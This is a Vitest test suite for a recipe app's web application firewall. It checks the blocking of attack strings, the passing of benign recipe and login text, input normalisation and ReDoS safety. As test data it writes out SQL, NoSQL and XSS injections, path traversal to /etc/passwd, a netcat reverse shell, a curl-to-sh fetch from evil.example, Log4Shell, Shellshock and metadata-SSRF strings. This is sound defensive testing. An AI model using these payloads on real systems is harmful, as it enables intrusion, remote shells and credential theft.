import { describe, expect, it } from 'vitest';
import { WAF_RULES, WAF_THRESHOLDS, inspectJson, inspectText, normalize, normalizeVariants, requestItems, walkJson } from '@/lib/security/waf';
import type { WafCategory } from '@/lib/security/waf';

/** [category, payload] - every one must block at the STRICT profile (auth endpoints). */
const MALICIOUS: [WafCategory, string][] = [
  // SQL injection
  ['sqli', "' OR '1'='1' --"],
  ['sqli', "admin'--"],
  ['sqli', "' UNION SELECT username,password FROM users--"],
  ['sqli', "'; DROP TABLE users;--"],
  ['sqli', "' OR SLEEP(5)--"],
  ['sqli', "%27%20OR%201%3D1--"],
  ['sqli', "%2527%2520OR%25201%253D1"],
  ['sqli', "' UN/**/iOn SeLeCt 1,2,3--"],
  ['sqli', "' UNION/**/SELECT/**/1,2,3--"],
  ['sqli', "1' AND 1=1"],
  ['sqli', '1 OR 1=1'],
  ['sqli', '" OR ""="'],
  ['sqli', "admin' #"],
  ['sqli', "'; EXEC xp_cmdshell('dir');--"],
  ['sqli', 'SELECT * FROM information_schema.tables'],
  ['sqli', "1; WAITFOR DELAY '0:0:5'"],
  ['sqli', "' || pg_sleep(5)--"],
  // NoSQL injection (string forms; object forms are in the JSON tests)
  ['nosqli', '{"$ne":null}'],
  ['nosqli', '{"email":{"$gt":""}}'],
  ['nosqli', '{"$regex":"^admin"}'],
  ['nosqli', 'x"; return true; var a="'],
  // XSS
  ['xss', '<script>alert(1)</script>'],
  ['xss', '<img src=x onerror=alert(1)>'],
  ['xss', '<svg/onload=alert(1)>'],
  ['xss', 'javascript:alert(1)'],
  ['xss', '<iframe src=//evil.example></iframe>'],
  ['xss', '%3Cscript%3Ealert(1)%3C/script%3E'],
  ['xss', '<ScRiPt>alert(1)</sCrIpT>'],
  ['xss', '&lt;script&gt;alert(1)&lt;/script&gt;'],
  ['xss', '＜script＞alert(1)＜/script＞'],
  ['xss', 'jav&#x61;script:alert(1)'],
  ['xss', 'javascript&colon;alert(1)'],
  ['xss', '<a href="data:text/html;base64,PHNjcmlwdD4=">x</a>'],
  ['xss', '<body onload=alert(1)>'],
  ['xss', '"><img src=x onerror=prompt(1)>'],
  ['xss', '<div style="width:expression(alert(1))" onmouseover=alert(2)>'],
  // path traversal
  ['path_traversal', '../../etc/passwd'],
  ['path_traversal', '..\\..\\windows\\win.ini'],
  ['path_traversal', '%2e%2e%2f%2e%2e%2fetc%2fpasswd'],
  ['path_traversal', '%252e%252e%252fetc%252fpasswd'],
  ['path_traversal', '/etc/passwd'],
  ['path_traversal', 'file:///etc/passwd'],
  ['path_traversal', '....//....//etc/passwd'],
  ['path_traversal', '/.env'],
  ['path_traversal', '/.git/config'],
  ['path_traversal', 'avatar%00.jpg'],
  // command injection and friends
  ['path_traversal', '; cat /etc/passwd'], // metacharacter AND a sensitive file: attributed to the heavier signature
  ['command_injection', '| nc 10.0.0.1 4444 -e /bin/sh'],
  ['command_injection', '$(whoami)'],
  ['command_injection', '&& curl http://evil.example/x | sh'],
  ['command_injection', '${jndi:ldap://127.0.0.1:1389/a}'],
  ['command_injection', '() { :;}; /bin/bash -c "id"'],
  ['command_injection', '/bin/sh -c id'],
  ['command_injection', 'powershell -enc AAAA'],
  ['command_injection', '%0d%0aSet-Cookie: admin=1'],
  ['path_traversal', '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'],
  ['command_injection', 'http://169.254.169.254/latest/meta-data/'],
];

/** Everything here is ordinary content and must NEVER block, at either profile. */
const BENIGN_ANYWHERE: string[] = [
  'Select the ripest tomatoes and wash them well',
  'Union Square cafe style salad',
  'Drop the temperature to 180C and bake for 20 minutes',
  'Mix 1 - 2 tbsp of oil; stir well',
  'salt & pepper to taste',
  "Mom's best dal tadka - 2 cups toor dal",
  "O'Brien",
  "D'Souza",
  "Ravi O'Neil",
  'Tom & "J" <b>bold</b> and <i>italic</i>',
  'https://example.com/a?b=c&d=e',
  '1/2 tsp turmeric, 1 1/2 cups rice',
  'temperature < 100 and > 50 degrees',
  'x < body temp',
  'Rinse; drain; drop in boiling water',
  'Bake at 200C; check at 20 min; serves 4',
  "If you don't have it; use butter",
  "An 'apple' a day keeps the doctor away",
  "It's 5 o'clock somewhere",
  'o\'brien@example.com',
  'first.last+tag@savora.test',
  'What can I cook with rice, dal and onions?',
  'Is this recipe safe for a peanut allergy?',
  'Can I substitute butter for oil 1:1?',
  'How long should I boil eggs (hard)?',
  'Ignore the lumps in the batter, they cook out',
  'mushroom',
  'bitter gourd',
  // SEC-A directive 7 feature corpus
  'how do I know when the saute is done; is 1 tbsp ok?',
  'Ingredients: Wheat flour (gluten), sugar; may contain traces of nuts. E322 (soy lecithin)',
  'Dal tadka\n1 cup toor dal\n2 tbsp ghee; salt to taste',
  '2 kg onions, a bunch of spinach, 500ml milk',
  'South-Indian comfort week',
  "Chef's special: 50% off",
  'c++',
  '(x',
  '$',
  // more prose
  'Serve with raita (yogurt, cucumber) & papad; garnish with coriander.',
  'Step 3: when the oil shimmers, add the cumin and wait until it sizzles.',
  'A 3-day weekend plan: dal, rice; paneer, roti; khichdi.',
  'Budget: Rs 2,500 per week for a household of 2',
  'Protein 20g, carbs 45g, fat 10g (per serving)',
  'dairy-free, gluten-free, nut-free',
  'Use a non-stick pan; do not overcrowd it',
  'Cooking time: 10-15 min',
  'Replace 1 cup of milk with 3/4 cup oat milk',
  'He said hello and then left',
  'What are the instructions for this recipe?',
  'Show me the rules for pressure cooking',
  'Add the onions and sauté until golden brown',
  'Mix flour and water; knead for 10 minutes; rest for 30',
  'select, copy and paste the list into your notes',
  'Add 1 tsp of baking powder and 1 tsp of salt',
  'Wait... then add the cream',
  'Tip: use the back of a spoon',
  'Gluten & dairy (milk) allergens',
  'Café au lait, crème brûlée, jalapeño',
  'नमस्ते: दाल तड़का',
];

/** Real browser header sets (user agent / referer) the STRICT profile sees on every login. */
const BROWSER_HEADERS: Record<string, string>[] = [
  { 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36', referer: 'http://localhost:3000/login?next=%2Faccount' },
  { 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 Edg/126.0.0.0', referer: 'https://savora.vercel.app/signup' },
  { 'user-agent': 'Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0', referer: 'https://savora.vercel.app/' },
  { 'user-agent': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15', origin: 'https://savora.vercel.app' },
  { 'user-agent': 'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Mobile Safari/537.36' },
  { 'user-agent': 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1' },
  { 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/126.0.0.0 Safari/537.36', referer: 'http://127.0.0.1:3000/login' },
  { 'user-agent': 'node', 'x-forwarded-for': '203.0.113.9, 10.0.0.1' },
];

/** Things a login/signup form legitimately carries; the strict profile must accept them. */
const BENIGN_AUTH_VALUES = [
  'asha@example.com',
  "o'brien@example.com",
  'Asha Rao',
  "Ravi D'Souza-Pinto",
  'S3cure-pass!',
  'Correct-Horse-Battery-9',
  'Zq4KfP9xLm2VbN7r!9',
  'my p@ss w0rd is long & strong',
];

const headerBag = (h: Record<string, string>) => ({ get: (n: string) => h[n.toLowerCase()] ?? null });

describe('WAF signatures', () => {
  it.each(MALICIOUS)('blocks %s payload at the strict profile: %s', (category, payload) => {
    const r = inspectText(payload, 'strict');
    expect(r.blocked, `${payload} -> score ${r.score} rules ${r.ruleIds.join(',')}`).toBe(true);
    expect(r.category, payload).toBe(category);
    expect(r.ruleIds.length).toBeGreaterThan(0);
  });

  it('the multi-signal payloads also block at the standard profile (free-text routes)', () => {
    for (const p of ["' OR '1'='1' --", "' UNION SELECT username,password FROM users--", '<script>alert(1)</script>', '../../etc/passwd', '; cat /etc/passwd', '${jndi:ldap://127.0.0.1:1389/a}', '<img src=x onerror=alert(1)>']) {
      expect(inspectText(p, 'standard').blocked, p).toBe(true);
    }
  });

  it.each(BENIGN_ANYWHERE)('never blocks benign text (both profiles): %s', (text) => {
    expect(inspectText(text, 'standard').blocked, text).toBe(false);
    // the strict profile is stricter by design (e.g. a quote followed by "--"), but ordinary prose still passes
    if (!/"\s--|'--|#/.test(text)) expect(inspectText(text, 'strict').blocked, text).toBe(false);
  });

  it.each(BENIGN_AUTH_VALUES)('accepts normal auth values at the strict profile: %s', (v) => {
    expect(inspectText(v, 'strict').blocked, v).toBe(false);
  });

  it.each(BROWSER_HEADERS)('accepts real browser header sets at the strict profile (%#)', (h) => {
    const items = requestItems('/api/auth/login', new URLSearchParams(), headerBag(h));
    expect(inspectText(items.map((i) => i.text).join('\n'), 'strict', 'header').blocked).toBe(false);
    expect(items.every((i) => !inspectText(i.text, 'strict', i.ctx).blocked)).toBe(true);
  });

  it('thresholds are 5 (strict) and 8 (standard)', () => {
    expect(WAF_THRESHOLDS).toEqual({ strict: 5, standard: 8 });
  });

  it('rule ids are unique and every rule has a weight and category', () => {
    const ids = WAF_RULES.map((r) => r.id);
    expect(new Set(ids).size).toBe(ids.length);
    expect(WAF_RULES.length).toBeGreaterThanOrEqual(35);
    for (const r of WAF_RULES) {
      expect(r.weight).toBeGreaterThan(0);
      expect(r.desc.length).toBeGreaterThan(3);
    }
  });
});

describe('normalisation', () => {
  it('decodes percent (repeatedly), entities, full-width characters and strips invisibles', () => {
    expect(normalize('%253Cscript%253E')).toBe('<script>');
    expect(normalize('&lt;b&gt;')).toBe('<b>');
    expect(normalize('＜script＞')).toBe('<script>');
    expect(normalize('ja\u200bva\u200bscript:')).toBe('javascript:');
    expect(normalize('A   B\t\nC')).toBe('a b c');
  });

  it('survives malformed percent sequences', () => {
    expect(() => normalize('%E0%A4%A')).not.toThrow();
    expect(() => normalize('%c0%ae%c0%ae/')).not.toThrow();
  });

  it('produces two variants when SQL comments are present (UNION/**/SELECT and UN/**/ION)', () => {
    const a = normalizeVariants('UNION/**/SELECT 1');
    const b = normalizeVariants('UN/**/ION SELECT 1');
    expect(a).toHaveLength(2);
    expect(b).toHaveLength(2);
    expect(a).toContain('union select 1');
    expect(b).toContain('union select 1');
  });
});

describe('JSON bodies', () => {
  it('blocks MongoDB operator KEYS with a single signature', () => {
    for (const body of [{ email: { $ne: null }, password: { $ne: null } }, { password: { $gt: '' } }, { email: { $regex: '^a' } }, { $where: 'sleep(10)' }, { a: { b: { $in: [1] } } }]) {
      const r = inspectJson(body, 'standard');
      expect(r.blocked, JSON.stringify(body)).toBe(true);
      expect(r.category).toBe('nosqli');
      expect(r.ruleIds).toContain('NOSQL-01');
    }
  });

  it('blocks prototype-pollution keys', () => {
    for (const body of [JSON.parse('{"__proto__":{"isAdmin":true}}'), { constructor: { prototype: { x: 1 } } }, JSON.parse('{"a":{"__proto__":1}}')]) {
      const r = inspectJson(body, 'standard');
      expect(r.blocked).toBe(true);
      expect(r.category).toBe('prototype_pollution');
    }
  });

  it('inspects nested strings and arrays', () => {
    expect(inspectJson({ ingredients: [{ name: 'salt', note: '<script>alert(1)</script>' }] }).blocked).toBe(true);
    expect(inspectJson({ ingredients: [{ name: 'Toor dal', quantity: '1 cup' }], steps: [{ instruction: 'Boil; simmer; serve.' }] }).blocked).toBe(false);
  });

  it('reports excessive depth / size instead of walking forever', () => {
    let deep: unknown = 'x';
    for (let i = 0; i < 40; i++) deep = { a: deep };
    expect(walkJson(deep).tooDeep).toBe(true);
    const wide = Object.fromEntries(Array.from({ length: 3000 }, (_, i) => [`k${i}`, 'v']));
    expect(walkJson(wide).truncated).toBe(true);
  });
});

describe('request lines', () => {
  it('flags operator syntax in query KEYS and traversal in the path', () => {
    const q = inspectText('category[$ne]', 'standard', 'key');
    expect(q.blocked).toBe(true);
    expect(q.ruleIds).toContain('NOSQL-02');
    expect(inspectText('/..%2f..%2f.env.local', 'standard', 'path').blocked).toBe(true);
    expect(inspectText('/api/recipes', 'standard', 'path').blocked).toBe(false);
  });

  it('flags log4shell / shellshock in headers', () => {
    expect(inspectText('${jndi:ldap://x/a}', 'standard', 'header').blocked).toBe(true);
    expect(inspectText('() { :;}; echo vulnerable', 'standard', 'header').blocked).toBe(true);
  });
});

describe('ReDoS safety', () => {
  const PATHOLOGICAL = [
    'a'.repeat(100_000),
    "'".repeat(50_000),
    '<'.repeat(50_000),
    ';'.repeat(30_000) + 'x',
    ' '.repeat(100_000) + '!',
    '%'.repeat(40_000),
    '$('.repeat(30_000),
    '`'.repeat(50_000),
    'on'.repeat(40_000) + '=',
    '../'.repeat(30_000),
    'union ' + 'select '.repeat(10_000),
    '" or '.repeat(10_000),
  ];

  it('every signature finishes quickly on 100 KB of pathological input', () => {
    for (const rule of WAF_RULES) {
      for (const input of PATHOLOGICAL) {
        const started = performance.now();
        rule.re.test(input);
        const took = performance.now() - started;
        expect(took, `${rule.id} on ${JSON.stringify(input.slice(0, 12))}`).toBeLessThan(250);
      }
    }
  });

  it('a full inspection of a 100 KB string stays fast', () => {
    const started = performance.now();
    inspectText("<a href='x'>".repeat(8000), 'standard');
    expect(performance.now() - started).toBeLessThan(500);
  });
});
